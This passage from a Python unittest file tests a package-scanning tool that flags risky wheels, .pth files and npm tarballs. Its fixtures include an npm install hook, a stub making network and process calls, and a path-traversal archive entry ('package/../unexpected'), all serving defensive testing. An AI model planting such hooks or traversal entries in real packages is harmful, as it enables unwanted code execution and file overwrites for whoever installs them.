                [f"{name}-1.0.data/{name}/extra"],
                contents={"demo.py": b"ctypes.WinDLL(placeholder)"},
            )
            evidence(self.cache, f"advisories:{name}==1.0", {})
            report = self.cli(12, "--json", "inspect", wheel, "--cache", self.cache)
            self.assertEqual(
                {r["rule"] for r in report["findings"]},
                {"source.native-loader", "layout.unsupported"},
            )
            self.assertEqual(report["wheels"][0]["files"], ["demo.py"])

    def test_pth_ignores_paths_preserves_import_line_numbers(self):
        path = self.root / "example.pth"
        path.write_text("a folder with spaces/\n  import skipped\nimport demo\n")
        report = self.cli(10, "--json", "inspect", path)
        self.assertEqual(
            report["reports"][0]["findings"][0]["subject"], "example.pth:3"
        )

    def test_tarball_requires_binding_and_never_extracts(self):
        root = (
            "package/package.json",
            b'{"scripts":{"install":"echo PRIVATE > unexpected"}}',
        )
        raw = self.archive(
            [
                root,
                ("package/a.js", b"fetch(x); spawn(y);"),
                ("package/binding.gyp", b"{}"),
            ]
        )
        self.assertEqual(
            self.scan("test.tgz", raw, 12), {"npm.no-trusted-tarball-binding"}
        )
        self.assertEqual(
            self.scan("test.tgz", raw, 11, "--integrity", integrity(b"other")),
            {"npm.integrity-mismatch"},
        )
        rules = self.scan("test.tgz", raw, 10, "--integrity", integrity(raw))
        self.assertEqual(
            rules, {"npm.lifecycle", "source.network-and-process", "npm.native-build"}
        )
        self.assertFalse((self.root / "package").exists())
        clean = self.archive([("package/package.json", b"{}")])
        self.scan("clean.tgz", clean, 0, "--integrity", integrity(clean))
        padded = bytearray(gzip.decompress(clean))
        padded[514] = 1
        bad_padding = gzip.compress(bytes(padded))
        self.assertIn(
            "package.unsupported-or-limit",
            self.scan(
                "bad.tgz", bad_padding, 12, "--integrity", integrity(bad_padding)
            ),
        )
        for bad in [
            raw + raw,
            raw[:-10],
            self.archive([root, root]),
            self.archive([("package/missing", b"")]),
            self.archive([root, ("package/../unexpected", b"")]),
            self.archive([root, ("package/link", None)]),
            self.archive([root, ("package/addon.node", b"")]),
            self.archive([root, ("package/huge", bytes(17 * 1024 * 1024))]),
        ]:
            self.scan("bad.tgz", bad, 12, "--integrity", integrity(bad))


if __name__ == "__main__":
    unittest.main()
